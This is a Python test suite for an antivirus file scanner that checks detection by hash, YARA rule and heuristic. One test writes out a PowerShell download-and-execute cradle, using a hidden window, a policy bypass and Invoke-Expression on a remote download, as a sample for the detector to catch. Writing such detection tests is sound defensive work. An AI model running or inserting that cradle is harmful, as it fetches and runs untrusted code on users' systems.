"""Tests for SentinelAV malware file scanner (SHA-256, YARA rules, heuristics)."""

from __future__ import annotations

import os
from pathlib import Path

from sentinel_av.config import SentinelConfig
from sentinel_av.scanner.engine import FileScanner, generate_eicar_bytes


def _make_scanner(tmp_path: Path) -> FileScanner:
    cfg = SentinelConfig(data_dir=tmp_path / "data")
    return FileScanner(cfg)


def test_clean_file_passes(tmp_path: Path) -> None:
    scanner = _make_scanner(tmp_path)
    clean_file = tmp_path / "notes.txt"
    clean_file.write_text("Hello world! Nothing suspicious here.\n", encoding="utf-8")

    result = scanner.scan_file(clean_file)
    assert result.status == "clean"
    assert result.findings == []
    assert len(result.sha256) == 64


def test_eicar_detected_via_sha256(tmp_path: Path) -> None:
    scanner = _make_scanner(tmp_path)
    eicar_file = tmp_path / "eicar.com"
    eicar_file.write_bytes(generate_eicar_bytes())

    result = scanner.scan_file(eicar_file)
    assert result.status == "infected"
    assert any(f.engine == "hash" and "EICAR" in f.rule_name for f in result.findings)


def test_yara_detects_suspicious_powershell(tmp_path: Path) -> None:
    scanner = _make_scanner(tmp_path)
    ps_file = tmp_path / "dropper.ps1"
    ps_file.write_text(
        "powershell -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand AAAA "
        "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://example.invalid/a')",
        encoding="utf-8",
    )

    result = scanner.scan_file(ps_file)
    assert result.status == "infected"
    assert any(f.engine == "yara" and f.rule_name == "Suspicious_PowerShell_Download_Exec" for f in result.findings)


def test_heuristics_detect_double_extension_and_disguised_pe(tmp_path: Path) -> None:
    scanner = _make_scanner(tmp_path)

    masquerade = tmp_path / "invoice.pdf.exe"
    masquerade.write_bytes(b"echo hello")
    res1 = scanner.scan_file(masquerade)
    assert res1.status == "infected"
    assert any(f.rule_name == "Double_Extension_Masquerade" for f in res1.findings)

    disguised_pe = tmp_path / "photo.jpg"
    disguised_pe.write_bytes(b"MZ" + b"\x00" * 128)
    res2 = scanner.scan_file(disguised_pe)
    assert res2.status == "infected"
    assert any(f.rule_name == "Disguised_PE_Executable" for f in res2.findings)


def test_heuristics_detect_high_entropy_executable(tmp_path: Path) -> None:
    scanner = _make_scanner(tmp_path)
    packed = tmp_path / "packed_loader.exe"
    packed.write_bytes(os.urandom(16384))

    result = scanner.scan_file(packed)
    assert result.status == "suspicious"
    assert any(f.rule_name == "High_Entropy_Executable" for f in result.findings)


def test_custom_hash_signature(tmp_path: Path) -> None:
    scanner = _make_scanner(tmp_path)
    sample = tmp_path / "custom_bad.bin"
    sample.write_bytes(b"unique-custom-malware-payload-12345")

    first = scanner.scan_file(sample)
    assert first.status == "clean"

    scanner.hash_db.add_custom_signature(first.sha256, name="Custom-Test-Malware", severity="critical")
    second = scanner.scan_file(sample)
    assert second.status == "infected"
    assert any(f.rule_name == "Custom-Test-Malware" for f in second.findings)
